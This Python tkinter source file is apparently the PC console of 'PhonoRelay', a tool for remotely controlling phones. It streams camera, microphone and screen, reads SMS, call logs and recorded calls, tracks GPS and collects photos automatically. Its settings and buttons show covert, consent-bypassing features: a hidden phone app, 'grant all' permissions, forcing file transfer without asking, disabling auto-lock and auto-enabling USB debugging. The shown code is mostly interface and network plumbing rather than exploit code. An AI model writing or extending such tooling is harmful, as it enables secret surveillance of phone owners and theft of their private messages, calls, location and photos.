# -*- coding: utf-8 -*-
"""
PhonoRelay PC v2.5 - interface graphique claire a motifs
Onglets : Camera & Micro | SMS | Journal d'appels | Appels enregistres
Console bas redimensionnable a la souris. Live iPhone integre.
"""

import json
import queue
import re
import os
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
import urllib.error
from datetime import datetime

import tkinter as tk
import collecte
from tkinter import ttk, messagebox

BASE = (os.path.dirname(sys.executable) if getattr(sys, "frozen", False)
        else os.path.dirname(os.path.abspath(__file__)))

VERSION_APP = "3.35"
DATE_VERSION = "21/12/2026"

# ------------------------ REGLAGES UTILISATEUR (defaults) ------------------------
REGLAGES_DEFAUT = {
    # --- VIDEO (camera) ---
    "video_largeur": 1280,        # px demandes au capteur
    "video_hauteur": 720,
    "video_interval_ms": 0,       # attente MIN entre 2 images cote tel (0 = libre, FPS max)
    "video_qualite": 45,          # JPEG q (20-90) — nettete vs poids
    "video_fps_client": 0,        # -framerate client ffplay (0 = auto)
    "video_rotation": 0,          # 0 / 90 / 180 / 270
    "video_miroir": False,        # retourne horizontalement ( selfie feel )
    # --- ECRAN (mirror) ---
    "ecran_largeur": 720,
    "ecran_qualite": 55,
    "ecran_densite": 160,         # dpi virtuel du mirror
    # --- AUDIO ---
    "audio_frequence": 44100,
    "audio_gain": 100,            # % (0-300) amplification cote PC
    "audio_sourdine": False,      # coupe la sortie PC sans stopper le flux
    "volume": 70,
    # --- PHOTO INSTANTANEE ---
    "photo_format": "jpg",
    "photo_qualite": 90,
    "photos_dossier": "Instantanes",
    # --- FENETRES LECTURE ---
    "fenetre_taille": 820,
    "fenetre_toujours_visible": False,
    # --- RESEAU / DETECTION ---
    "detection_secondes": 6,
    "surveillant_intervalle_s": 30,
    "auto_reveil_delai_s": 60,
    "balise_interval_s": 4,
    # --- INTERFACE ---
    "console_hauteur": 235,
    "theme_accent": "#2f7fe0",
    "journal_lignes_max": 500,    # rotation du journal (memoire)
    # --- DIVERS ---
    "titre_fenetres": "PhonoRelay {flux}",   # gabarit titres
    "verrou_auto_off": False,     # verrouillage auto neutralise + reapplique
    "usb_debug_auto": True,       # Blocage auto OFF + Debogage USB ON (Samsung)
    "collecte_auto": True,        # rapatriement automatique des photos
    "collecte_intervalle_min": 15,
    "collecte_dossier": "Collecte",
    "usb_mtp_auto": True,         # force « transfert de fichiers » sans demander
    # --- AUTO-DÉBIT (régulateur) ---
    "auto_debit": True,           # ON par defaut : adapte selon le reseau
    "debit_profils": {
        "excellent": {"video_largeur": 1280, "video_qualite": 55, "video_interval_ms": 0,
                      "ecran_largeur": 720,  "ecran_qualite": 60},
        "bon":       {"video_largeur": 960,  "video_qualite": 45, "video_interval_ms": 0,
                      "ecran_largeur": 540,  "ecran_qualite": 50},
        "moyen":     {"video_largeur": 720,  "video_qualite": 38, "video_interval_ms": 60,
                      "ecran_largeur": 480,  "ecran_qualite": 45},
        "faible":    {"video_largeur": 640,  "video_qualite": 30, "video_interval_ms": 140,
                      "ecran_largeur": 400,  "ecran_qualite": 35},
        "critique":  {"video_largeur": 480,  "video_qualite": 24, "video_interval_ms": 300,
                      "ecran_largeur": 360,  "ecran_qualite": 28},
    },
    # verrouils utilisateur (False = laisser l'auto-adjuster changer ce param)
    "manual_locks": {
        "video_largeur": False, "video_qualite": False,
        "video_interval_ms": False, "ecran_largeur": False,
    },
}

class Reglages(dict):
    """Dictionnaire persistant avec defaults garantis."""
    FICH = os.path.join(BASE, "reglages.json")

    def __init__(self):
        super().__init__(REGLAGES_DEFAUT)
        self.charger()

    def charger(self):
        try:
            with open(self.FICH, encoding="utf-8") as f:
                donnees = json.load(f)
            for c, v in donnees.items():
                self[c] = v
        except Exception:
            pass

    def sauver(self):
        try:
            with open(self.FICH, "w", encoding="utf-8") as f:
                json.dump(dict(self), f, indent=1)
        except OSError:
            pass

REGL = Reglages()

def _sync_version_apk():
    """Lit le versionCode reel de l'APK presente pour annoncer juste."""
    global VERSION_APK_ATTENDUE
    try:
        gradle = open(os.path.join(BASE, "AppTelephone", "app", "build.gradle"),
                      encoding="utf-8").read()
        m = re.search(r"versionCode\s+(\d+)", gradle)
        if m:
            VERSION_APK_ATTENDUE = int(m.group(1))
    except Exception:
        pass
BSN = "\n"   # saut de ligne pour les textes multi-lignes du journal
VERSION_APK_ATTENDUE = 28   # repli si build.gradle est absent
_sync_version_apk()

# ---------------- palette claire ----------------
COUL = {
    "fond":      "#eaf1f8",
    "fond2":     "#dde9f4",
    "carte":     "#ffffff",
    "bord":      "#cfddeb",
    "texte":     "#182b40",
    "faible":    "#5c7288",
    "accent":    "#2f7fe0",
    "accent2":   "#17477e",
    "vert":      "#27a35f",
    "rouge":     "#d95050",
    "jaune":     "#dd9426",
    "stripe":    "#f2f7fc",
    "sel":       "#dcecfa",
}

FFPLAY_CANDIDATS = [
    "C:/Users/Dell/tools/ffmpeg/bin/ffplay.exe",
    os.path.join(BASE, "ffmpeg", "bin", "ffplay.exe"),
    os.path.join(BASE, "..", "..", "ffmpeg", "bin", "ffplay.exe"),
]
SCRCPY_CANDIDATS = [
    os.path.join(BASE, "scrcpy-win64-v5.0.1", "scrcpy.exe"),
    os.path.join(BASE, "scrcpy", "scrcpy.exe"),
]

APPEL_TYPES = {1: "Entrant", 2: "Sortant", 3: "Manque", 4: "Messagerie",
               5: "Refuse", 6: "Renvoi"}


def ffplay_exe():
    for c in FFPLAY_CANDIDATS:
        if os.path.isfile(c):
            return c
    try:
        r = subprocess.run(["where", "ffplay"], capture_output=True, text=True,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        out = (r.stdout or "").strip().splitlines()
        return out[0] if out else None
    except OSError:
        return None


def http_get_text(url, timeout=8):
    with urllib.request.urlopen(url, timeout=timeout) as r:
        return r.read().decode("utf-8", "ignore")


def http_get_bytes(url, timeout=15):
    with urllib.request.urlopen(url, timeout=timeout) as r:
        return r.read()


# ---- File globale nourrie par l'ecouteur permanent ----
TROUVES_G = {}
TROUVES_LOCK = threading.Lock()
_ECOUTEUR_PARTI = [False]


def _start_ecouteur_global():
    """UN SEUL socket 47474 pour toute l'app : ecoute les balises,
    les enregistre, et REPOND au telephone (annonce d'APK dispo)."""
    if _ECOUTEUR_PARTI[0]:
        return
    _ECOUTEUR_PARTI[0] = True

    def ecoute():
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sk.bind(("", 47474))
            sk.settimeout(1.0)
        except OSError:
            return
        while True:
            try:
                data, addr = sk.recvfrom(4096)
                o = json.loads(data.decode("utf-8", "ignore"))
                if o.get("app") == "phonerelay":
                    with TROUVES_LOCK:
                        TROUVES_G[o.get("ip", addr[0])] = {
                            "token": o.get("token", ""),
                            "vc": int(o.get("vc", 0)),
                            "fcm": o.get("fcm", ""),
                            "vu_le": time.time()}
                    # reponse : informe le telephone qu'une APK plus recente existe
                    reponse = json.dumps({
                        "pc": "phonerelay_pc",
                        "apk_vc": VERSION_APK_ATTENDUE,
                        "apk_port": getattr(_start_ecouteur_global, "port_apk", 8890)})
                    try:
                        sk.sendto(reponse.encode(), (addr[0], addr[1]))
                    except OSError:
                        pass
            except socket.timeout:
                pass
            except Exception:
                pass

    threading.Thread(target=ecoute, daemon=True).start()


def decouvrir_relay(attente=6.0):
    """Attend que des telephones soient vus par l'ecouteur permanent."""
    _start_ecouteur_global()
    fin = time.time() + attente
    while time.time() < fin:
        with TROUVES_LOCK:
            copie = {k: dict(v) for k, v in TROUVES_G.items()
                     if time.time() - v.get("vu_le", 0) < 30}
        if copie:
            return copie
        time.sleep(0.4)
    return {}


def adb_exe():
    cand = [os.path.join(BASE, "scrcpy-win64-v5.0.1", "adb.exe"),
            os.path.join(BASE, "scrcpy", "adb.exe")]
    r = c = None
    for c in cand:
        if os.path.isfile(c):
            return c
    return None


def fmt_date(ms):
    try:
        return datetime.fromtimestamp(int(ms) / 1000).strftime("%d/%m/%Y %H:%M:%S")
    except Exception:
        return str(ms)


def fmt_duree(sec):
    sec = int(sec or 0)
    if sec < 60:
        return f"{sec} s"
    if sec < 3600:
        return f"{sec // 60} min {sec % 60:02d} s"
    return f"{sec // 3600} h {(sec % 3600) // 60:02d} min"


# ==================================================================
# Widgets dessines : bouton arrondi + interrupteur moderne
# ==================================================================
class Bouton(tk.Canvas):
    """Bouton FIN et style : contour elegant, fond discret,
    lumiere douce au survol, enfoncement subtil au clic."""

    PALETTE = {
        #          ( contour,        texte,      fond normal, fond survol, lueur )
        "normal":  ("#c3d5e8", "#17477e", "#f7fafd", "#e9f2fc", "#dcebfb"),
        "accent":  ("#2f7fe0", "#2f7fe0", "#f0f7ff", "#dcecfa", "#c8e2fa"),
        "danger":  ("#d96666", "#c33d3d", "#fdf3f3", "#fbe3e3", "#f8d4d4"),
        "success": ("#2ea561", "#1d8f52", "#f1faf5", "#ddf3e8", "#cbecd9"),
    }

    def __init__(self, parent, texte, commande=None, genre="normal",
                 largeur=150, hauteur=30, police_txt=("Segoe UI", 9, "bold"),
                 **kw):
        pal = self.PALETTE.get(genre, self.PALETTE["normal"])
        fond_parent = parent["bg"] if isinstance(parent, tk.Frame) else COUL["fond"]
        super().__init__(parent, width=largeur, height=hauteur + 2,
                         bg=fond_parent, highlightthickness=0, bd=0,
                         cursor="hand2", **kw)
        self.contour, self.txt_coul, self.fond_n, self.fond_h, self.lueur = pal
        self.genre = genre
        self.commande = commande
        self._txt = texte
        self._police = police_txt
        self._survole = False
        self._pressee = False
        self.W, self.H, self.R = largeur, hauteur, 10
        self.bind("<Enter>", lambda e: self._set(survole=True))
        self.bind("<Leave>", lambda e: self._set(survole=False))
        self.bind("<ButtonPress-1>", lambda e: self._set(pressee=True))
        self.bind("<ButtonRelease-1>", self._relache)
        self._rendu()

    def _set(self, survole=None, pressee=None):
        if not self.winfo_exists():
            return
        if survole is not None: self._survole = survole
        if pressee is not None: self._pressee = pressee
        self._rendu()

    def _relache(self, _e):
        try:
            if self._pressee and self.commande:
                self._pressee = False
                self.commande()        # peut DETRUIRE la fenetre parent
                if self.winfo_exists():
                    self._rendu()
        except Exception:
            pass

    @staticmethod
    def _mix(c1, c2, t):
        return "#{:02x}{:02x}{:02x}".format(
            *[int(int(c1[a:b], 16) + (int(c2[a:b], 16) - int(c1[a:b], 16)) * t)
              for a, b in ((1, 3), (3, 5), (5, 7))])

    def _rendu(self):
        if not self.winfo_exists():
            return
        try:
            self.delete("all")
        except Exception:
            return
        W, H, R = self.W, self.H, self.R
        decal = 1 if self._pressee else 0

        # fond (discret) + halo de lueur au survol
        if self._survole:
            self.create_rectangle(1, decal, W - 1, decal + H,
                                  fill=self.lueur, outline="")
        fond = self.fond_h if self._survole else self.fond_n
        contour = self.contour
        if self._pressee:
            fond = self._mix(fond, "#000000", 0.05)
            contour = self._mix(contour, "#000000", 0.12)

        # corps fin : contour arrondi SANS remplissage opaque (lui laisse
        # la teinte pale), pour un look de "pill outline" moderne
        cv_create = self.create_polygon
        pts = [R, 1 + decal, W - R, 1 + decal, W - 1, 1 + decal,
               W - 1, R + decal, W - 1, H - R + decal, W - 1, H - 1 + decal,
               W - R, H - 1 + decal, R, H - 1 + decal, 1, H - 1 + decal,
               1, R + decal, 1, 1 + decal]
        self.create_polygon(pts, smooth=True, fill=fond, outline="")
        self.create_polygon(pts, smooth=True,
                            fill="", outline=contour, width=1)

        # texte centre, avec point d'accent discret a gauche si colore
        y_txt = H // 2 + decal + 1
        self.create_text(W // 2 + 3, y_txt, text=self._txt,
                         fill=self.txt_coul, font=self._police)
        if self.genre != "normal":
            self.create_oval(9, y_txt - 1, 12, y_txt + 2,
                             fill=self.contour, outline="")

    # compat ancienne API
    def set_texte(self, t):
        self._txt = t; self._rendu()

    def _dessine(self, *a, **k):
        self._rendu()

    @property
    def bg(self): return self.fond_n
    @property
    def fg(self): return self.txt_coul


class Bascule(tk.Canvas):
    """Interrupteur pilule on/off moderne."""

    def __init__(self, parent, variable, commande=None, label=""):
        super().__init__(parent, width=118, height=34,
                         bg=parent["bg"], highlightthickness=0, bd=0,
                         cursor="hand2")
        self.var = variable
        self.cmd = commande
        self.label = label
        self.trace_id = variable.trace_add("write", lambda *_: self.redessine())
        self.bind("<Button-1>", self._clic)
        self.redessine()

    def _clic(self, _e):
        self.var.set(not self.var.get())
        if self.cmd:
            self.cmd()

    def redessine(self):
        self.delete("all")
        on = bool(self.var.get())
        # pilule
        coul = COUL["vert"] if on else "#b9c9d9"
        self.create_roundrect = None
        self.create_arc  # noop
        r = 16
        self.create_polygon(
            [r, 2, 68 - r, 2, 66, 2, 66, r, 66, 32 - r, 66, 32,
             68 - r, 32, r, 32, 2, 32, 2, r, 2, 2],
            smooth=True, fill=coul, outline=coul)
        # pommeau
        x = 48 if on else 16
        self.create_oval(x, 4, x + 24, 28, fill="#ffffff", outline="#93a7ba")
        self.create_text(114, 16, anchor="e", text=self.label,
                         fill=COUL["texte"], font=("Segoe UI", 11, "bold"))


# ==================================================================
class PhonoRelayApp(tk.Tk):

    SES = {}
    SES_cond = threading.Condition()
    SEQ_CMD = 0

    def __init__(self):
        super().__init__()
        self.title(f"PhonoRelay v{VERSION_APP} — Contrôle du téléphone")
        self.geometry("1000x700")
        self.minsize(860, 600)
        self.configure(bg=COUL["fond"])
        self.protocol("WM_DELETE_WINDOW", self.on_quitter)

        self.ip = tk.StringVar()
        self.token = tk.StringVar()
        self.etat = tk.StringVar(value="○  Non connecté")
        self.face = tk.StringVar(value="Arrière")
        self.batterie = tk.StringVar(value="")   # "🔋 87 % ⚡"
        self._batt_thread_en_cours = False
        self.flux = {}
        self.connecte = False
        self.url_tunnel = None
        self.url_tunnel_envoye = None
        self.proc_tunnel = None
        self.ios_actif = None
        self._q_ui = queue.Queue()   # interventions UI des threads
        self._onglet_choisi = 0      # index du tab selectionne PAR l'utilisateur
        self._resize_en_cours = [False, None]  # (flag, timer)

        self._styliser()
        self._construire_ui()
        self._demarrer_recepteur_iphone()
        self._demarrer_serveur_apk()
        threading.Thread(target=self._ouvrir_parefeu_si_besoin,
                         daemon=True).start()
        self._cycle_batterie(premier=True)  # mesures rapprochees au debut
        self.bind("<Configure>", self._protecteur_redimensionnement, add="+")
        self.after(120, self._pompe_ui)
        self.after(2500, self._veille_usb)      # recuperation USB automatique
        self.after(10_000, self._surveillant)   # automation permanente
        self.after(12_000, self._surveillant_onboarding)  # nouvel appareil
        self.after(600, self._molette_globale)    # molette universelle
        self.after(20_000, self._tour_regulateur)  # régulateur auto-débit
        self.after(8_000, lambda: self.verifier_versions(
            silencieux=True, relancer_exes=False))
        self.after(25_000, self._boucle_canaux_internet)  # F+G permanents
        self.after(9_000, self._boucle_verrou)             # verrouillage auto
        self.after(11_000, self._boucle_usb_debug)         # Blocage auto + Débogage USB
        self.after(20_000, self._boucle_collecte)          # photos automatiques
        threading.Thread(target=self._decouverte_initiale, daemon=True).start()

    # ------------------------------------------------------------------
    def _styliser(self):
        st = ttk.Style(self)
        st.theme_use("clam")
        st.configure(".", background=COUL["fond"], foreground=COUL["texte"],
                     fieldbackground="#ffffff", bordercolor=COUL["bord"],
                     lightcolor=COUL["carte"], darkcolor=COUL["fond"])
        st.configure("TFrame", background=COUL["fond"])
        st.configure("TNotebook", background=COUL["fond"], borderwidth=0,
                     tabmargins=(10, 8, 10, 0))
        st.configure("TNotebook.Tab", background=COUL["fond2"],
                     foreground=COUL["faible"], font=("Segoe UI", 11, "bold"),
                     padding=(20, 9), borderwidth=0)
        st.map("TNotebook.Tab",
               background=[("selected", COUL["accent"])],
               foreground=[("selected", "#ffffff")],
               expand=[("selected", (1, 1, 1, 0))])
        st.configure("Entree.TEntry", insertcolor=COUL["texte"],
                     fieldbackground="#ffffff", bordercolor=COUL["bord"],
                     lightcolor=COUL["bord"], padding=4)
        st.configure("Combo.TCombobox", arrowsize=14, padding=4)
        st.configure("Table.Treeview", background="#ffffff", fieldbackground="#ffffff",
                     foreground=COUL["texte"], rowheight=30,
                     font=("Segoe UI", 10), borderwidth=0)
        st.configure("Table.Treeview.Heading", background=COUL["fond2"],
                     foreground=COUL["accent2"], font=("Segoe UI", 10, "bold"),
                     padding=(8, 7), relief="flat")
        st.map("Table.Treeview",
               background=[("selected", COUL["sel"])],
               foreground=[("selected", COUL["accent2"])])
        st.configure("Vertical.TScrollbar", background=COUL["fond2"],
                     troughcolor="#ffffff", borderwidth=0, arrowcolor=COUL["faible"])
        st.configure("Sep.HORIZONTAL", background=COUL["bord"])
        st.configure("TPaned", background=COUL["fond"])

    # ------------------------------------------------------------------
    def _construire_ui(self):
        # ============ zone haute (depliable via PanedWindow) ============
        haut_zone = tk.Frame(self, bg=COUL["fond"])

        # ---------- bandeau decoratif ----------
        bande = tk.Canvas(haut_zone, height=96, bg=COUL["fond"],
                          highlightthickness=0, bd=0)
        bande.pack(fill="x")
        bande.bind("<Configure>", lambda e: self._plan_bandeau(
            bande, e.width, 96))
        self.lbl_etat = tk.Label(bande, textvariable=self.etat,
                                 bg="#ffffff", fg=COUL["vert"],
                                 font=("Segoe UI", 10, "bold"), padx=14, pady=5)
        self.lbl_etat.place(relx=0.985, rely=0.5, anchor="e")
        self.lbl_batt = tk.Label(bande, textvariable=self.batterie,
                                 bg="#ffffff", fg=COUL["accent2"],
                                 font=("Segoe UI", 11, "bold"), padx=12, pady=5)
        self.lbl_batt.place(relx=0.985, rely=0.5, anchor="e", x=-self.winfo_reqwidth()
                            if False else -(len(self.etat.get()) * 9 + 44))

        # ---------- barre connexion ----------
        conn = tk.Frame(haut_zone, bg=COUL["fond"])
        conn.pack(fill="x", padx=16, pady=(2, 8))
        tk.Label(conn, text="Téléphone", bg=COUL["fond"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold")).pack(side="left")
        ttk.Entry(conn, textvariable=self.ip, width=16, style="Entree.TEntry",
                  font=("Segoe UI", 10)).pack(side="left", padx=(6, 16))
        tk.Label(conn, text="Jeton", bg=COUL["fond"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold")).pack(side="left")
        ttk.Entry(conn, textvariable=self.token, width=12, style="Entree.TEntry",
                  font=("Segoe UI", 10)).pack(side="left", padx=6)
        Bouton(conn, "⟳  Détecter", commande=self.detecter,
               largeur=110, hauteur=30).pack(side="left", padx=(16, 6))
        Bouton(conn, "●  Se connecter", commande=self.connecter, genre="accent",
               largeur=140, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "⤓  Installer/Tout accorder", commande=self.maj_manuelle,
               largeur=200, hauteur=30).pack(side="left", padx=6)
        self.btn_app_cachee = Bouton(conn, "🔑 Afficher l'app cachée",
               commande=self.toggle_app_telephone,
               largeur=195, hauteur=30)
        self.btn_app_cachee.pack(side="left", padx=6)
        Bouton(conn, "🎯 Portail (QR)", commande=self.portail_nouveau_tel,
               largeur=145, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "➕ Ajouter un téléphone", commande=self.assistant_nouveau_tel,
               largeur=195, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "⚙ Automatismes :  ",
               commande=self.fenetre_automatismes,
               largeur=170, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "🔔 Réveiller", commande=self.reveiller_tel_a_la_demandede,
               largeur=135, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "✓ Versions", commande=self.fenetre_versions,
               largeur=125, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "📶 Multi-can >", commande=self.bouton_multi_canaux,
               largeur=135, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "📤 Partager l'APK", commande=self.partager_apk,
               largeur=165, hauteur=30).pack(side="left", padx=6)
        Bouton(conn, "🍏 Assistant iPhone", commande=self.assistant_iphone,
               largeur=180, hauteur=30).pack(side="left", padx=6)

        # ---------- onglets ----------
        self.onglets = ttk.Notebook(haut_zone)
        self.onglets.pack(fill="both", expand=True, padx=12, pady=(2, 8))

        self.tab_dash = ttk.Frame(self.onglets, style="TFrame")
        self.tab_flux = ttk.Frame(self.onglets, style="TFrame")
        self.tab_sms = ttk.Frame(self.onglets, style="TFrame")
        self.tab_appels = ttk.Frame(self.onglets, style="TFrame")
        self.tab_rec = ttk.Frame(self.onglets, style="TFrame")
        self.tab_regl = ttk.Frame(self.onglets, style="TFrame")
        self.tab_gps = ttk.Frame(self.onglets, style="TFrame")
        self.tab_collecte = ttk.Frame(self.onglets, style="TFrame")
        self.onglets.add(self.tab_dash, text="🛰  Tableau de bord")
        self.onglets.add(self.tab_flux, text="📹  Caméra · Micro · Écran")
        self.onglets.add(self.tab_sms, text="💬  SMS")
        self.onglets.add(self.tab_appels, text="📞  Journal d'appels")
        self.onglets.add(self.tab_rec, text="🎧  Appels enregistrés")
        self.onglets.add(self.tab_regl, text="⚙  Réglages")
        self.onglets.add(self.tab_gps, text="🗺  GPS")
        self.onglets.add(self.tab_collecte, text="📦  Collecte")

        self.onglets.bind("<Button-1>", self._clic_onglet, add="+")
        self.onglets.bind("<<NotebookTabChanged>>", self._tab_changed, add="+")
        self._remplir_tab_dash()
        self._remplir_tab_flux()
        self._remplir_tab_sms()
        self._remplir_tab_appels()
        self._remplir_tab_rec()
        self._remplir_tab_regl()
        self._remplir_tab_gps()
        self._remplir_tab_collecte()

        # ============ zone basse : console REDIMENSIONNABLE ============
        bas_zone = tk.Frame(self, bg=COUL["carte"],
                            highlightbackground=COUL["bord"],
                            highlightthickness=1)
        en_tete_log = tk.Frame(bas_zone, bg=COUL["carte"])
        en_tete_log.pack(fill="x")
        tk.Label(en_tete_log, text="📜  Journal d'activité",
                 bg=COUL["carte"], fg=COUL["accent2"],
                 font=("Segoe UI", 10, "bold")).pack(side="left", padx=10, pady=(6, 2))
        def copier_journal():
            texte = self.log.get("1.0", "end").strip()
            self.clipboard_clear()
            self.clipboard_append(
                "=== Journal PhonoRelay " + VERSION_APP + " ===" + BSN + texte)
            self.note("[OK] Journal complet copié dans le presse-papiers "
                      "(collez-le où vous voulez).", "ok")
        bf = tk.Frame(en_tete_log, bg=COUL["carte"])
        bf.pack(side="right", padx=6)
        Bouton(bf, "🧹 Effacer", commande=self.effacer_journal,
               largeur=110, hauteur=24).pack(side="left", padx=2)
        Bouton(bf, "🧪 TEST complet", commande=lambda: threading.Thread(
            target=self.diag_complet, daemon=True).start(),
               largeur=150, hauteur=24).pack(side="left", padx=2)
        Bouton(bf, "📋 Copier le journal", commande=copier_journal,
               largeur=165, hauteur=24).pack(side="left", padx=2)
        tk.Label(en_tete_log,
                 text="— tirez la poignée grise pour agrandir —",
                 bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 8)).pack(side="right", padx=4)
        cadre_txt = tk.Frame(bas_zone, bg=COUL["carte"])
        cadre_txt.pack(fill="both", expand=True)
        self.log = tk.Text(cadre_txt, height=8, bg="#fbfdff", fg=COUL["texte"],
                           relief="flat", font=("Consolas", 10), wrap="word",
                           selectbackground=COUL["sel"], bd=0,
                           highlightthickness=0, padx=10, pady=6,
                           state="normal")
        scrl = ttk.Scrollbar(cadre_txt, orient="vertical", command=self.log.yview)
        self.log.configure(yscrollcommand=scrl.set)
        scrl.pack(side="right", fill="y")
        self.log.pack(side="left", fill="both", expand=True)
        self.log.tag_config("ok", foreground=COUL["vert"])
        self.log.tag_config("ko", foreground=COUL["rouge"])
        self.log.tag_config("info", foreground=COUL["jaune"])
        self.log.tag_config("dim", foreground=COUL["faible"])

        # assemblage : console en bas, LARGEUR PLEINE, HAUTEUR AJUSTABLE
        # (poignee grise entre les onglets et le journal)
        self.console_h = int(REGL.get("console_hauteur", 235))
        bas_zone.pack_propagate(False)
        bas_zone.configure(height=self.console_h)
        sep = tk.Frame(self, height=8, bg=COUL["bord"],
                       cursor="sb_v_double_arrow")
        bas_zone.pack(side="bottom", fill="x")
        sep.pack(side="bottom", fill="x")
        haut_zone.pack(side="top", fill="both", expand=True)
        sep.bind("<B1-Motion>", self._glisser_console)
        sep.bind("<Double-1>", lambda e: self._fixer_console(int(REGL.get('console_hauteur', 235))))
        self._sep_console = sep
        self._bas_zone = bas_zone

        self.note(f"Bienvenue dans PhonoRelay v{VERSION_APP} "
                  f"(parue le {DATE_VERSION}). Détection du téléphone...", "info")

    # ---- réglage de la hauteur de console ----
    def _glisser_console(self, evt):
        bas_haut_fen = self.winfo_rooty() + self.winfo_height()
        nouvelle = int(bas_haut_fen - evt.y_root) - 4
        self._fixer_console(nouvelle)

    def _fixer_console(self, h):
        h = max(60, min(int(h), 620))
        self.console_h = h
        self._bas_zone.configure(height=h)

    # ---------- batterie ----------
    def _maj_badge_batterie(self, pct, en_charge):
        if pct is None or pct < 0:
            self.batterie.set("")
            return
        icone = ("⚡" if en_charge else "🔋")
        if en_charge:
            couleur = COUL["vert"]
        elif pct <= 15:
            couleur = COUL["rouge"]
        elif pct <= 35:
            couleur = COUL["jaune"]
        else:
            couleur = COUL["accent2"]
        self.batterie.set(f"{icone} {pct} %" + (" en charge" if en_charge else ""))
        self.lbl_batt.config(fg=couleur)

    def _cycle_batterie(self, premier=False):
        if self.connecte and not self._batt_thread_en_cours:
            self._batt_thread_en_cours = True
            def releve():
                try:
                    brut = http_get_text(
                        f"http://{self.ip.get().strip()}:8888/battery?t={self.token.get().strip()}",
                        timeout=6)
                    d = json.loads(brut)[0]
                    self.sur_ui(lambda: self._maj_badge_batterie(
                        d.get("pct", -1), bool(d.get("en_charge"))))
                except Exception:
                    self.sur_ui(lambda: self.batterie.set(""))
                finally:
                    self._batt_thread_en_cours = False
            threading.Thread(target=releve, daemon=True).start()
        # apres connexion : mesures rapprochees ; ensuite toutes les minutes
        self.after(15_000 if premier else 60_000, lambda: self._cycle_batterie())

    def _batterie_immediate(self):
        """Appelee des qu'une connexion reussit."""
        if not self._batt_thread_en_cours:
            self._batt_thread_en_cours = True
            def releve():
                try:
                    brut = http_get_text(
                        f"http://{self.ip.get().strip()}:8888/battery?t={self.token.get().strip()}",
                        timeout=6)
                    d = json.loads(brut)[0]
                    self.sur_ui(lambda: self._maj_badge_batterie(
                        d.get("pct", -1), bool(d.get("en_charge"))))
                except Exception:
                    self.sur_ui(lambda: self.batterie.set(""))
                finally:
                    self._batt_thread_en_cours = False
            threading.Thread(target=releve, daemon=True).start()

    # ---------- bandeau ----------
    _bande_prog = False
    _bande_att = None

    def _plan_bandeau(self, cv, w, h):
        """Evite de redessiner des centaines de fois pendant un etirement."""
        self._bande_att = (cv, w, h)
        if not self._bande_prog:
            self._bande_prog = True
            self.after_idle(self._tire_bandeau)

    def _tire_bandeau(self):
        self._bande_prog = False
        if self._bande_att:
            cv, w, h = self._bande_att
            try:
                self._dessiner_bandeau(cv, w, h)
            except Exception:
                pass
    def _degrade(self, cv, x0, y0, x1, y1, c1, c2, vertical=False):
        r1, g1, b1 = int(c1[1:3], 16), int(c1[3:5], 16), int(c1[5:7], 16)
        r2, g2, b2 = int(c2[1:3], 16), int(c2[3:5], 16), int(c2[5:7], 16)
        n = (y1 - y0) if vertical else (x1 - x0)
        pas = 3
        for i in range(0, n, pas):
            t = i / max(n - 1, 1)
            c = "#{:02x}{:02x}{:02x}".format(
                int(r1 + (r2 - r1) * t), int(g1 + (g2 - g1) * t),
                int(b1 + (b2 - b1) * t))
            if vertical:
                cv.create_line(x0, y0 + i, x1, y0 + i, fill=c)
            else:
                cv.create_line(x0 + i, y0, x0 + i, y1, fill=c)

    def _dessiner_bandeau(self, cv, w, h):
        """Bandeau apaisant : degrade doux, disques flous, vaguelette lisse."""
        cv.delete("all")
        # degrade tres doux (bleu ciel profond -> marine calme)
        self._degrade(cv, 0, 0, w, h, "#2b6fce", "#173a63")

        # disques pleins translucides empiles (effet halo, ZERO trait sec)
        halos = [
            (w * 0.16, h * 1.55, 170, "#3879d8", "#3d7fdd", 14),
            (w * 0.34, h * -0.85, 120, "#3a7cd6", "#4083e0", 12),
            (w * 0.62, h * 1.70, 200, "#2a67b8", "#2f6ec4", 16),
            (w * 0.85, h * -0.60, 110, "#4285dd", "#4a8de4", 12),
            (w * 0.98, h * 1.30, 150, "#2e6cbf", "#3373c9", 14),
        ]
        for cx, cy, rayon, coul_int, coul_ext, anneaux in halos:
            # degrades radiaux simules : anneaux concentriques pleins,
            # du ton externe vers le ton interne, sans contour visible
            for i in range(anneaux, 0, -1):
                r = rayon * i / anneaux
                t = i / anneaux
                ci = int(coul_int[1:3], 16); gi = int(coul_int[3:5], 16); bi = int(coul_int[5:7], 16)
                ce = int(coul_ext[1:3], 16); ge = int(coul_ext[3:5], 16); be = int(coul_ext[5:7], 16)
                cc = "#{:02x}{:02x}{:02x}".format(
                    int(ci + (ce - ci) * t), int(gi + (ge - gi) * t),
                    int(bi + (be - bi) * t))
                cv.create_oval(cx - r, cy - r, cx + r, cy + r,
                               fill=cc, outline=cc)

        # UNE vaguelette lisse (sinusoide large, amplitude douce)
        import math as _math
        pts = []
        pas = 6
        for x in range(0, w + pas, pas):
            y = h - 10 - 5 * _math.sin(x / 55.0)
            pts += [x, y]
        cv.create_line(*pts, fill="#5f97dd", width=2, smooth=True)
        cv.create_line(*[c if i % 2 == 0 else c + 3 for i, c in enumerate(pts)],
                       fill="#3a72b8", width=1, smooth=True)

        # discret rideau de points, espace tres aere, coins uniquement
        pas_pt, marge = 16, 46
        for gx in range(marge, w - 220, pas_pt):
            for gy in range(marge, h - 18, pas_pt):
                if (gx // pas_pt + gy // pas_pt) % 2 == 0:
                    cv.create_oval(gx, gy, gx + 2, gy + 2,
                                   fill="#4c86cf", outline="")

        # titre + version (fort contraste, lisible au premier regard)
        cv.create_text(30, 34, anchor="w", text="📱 PhonoRelay",
                       fill="#ffffff", font=("Segoe UI Semibold", 20))
        # pilule de version : fond contrasting + gros texte lisible
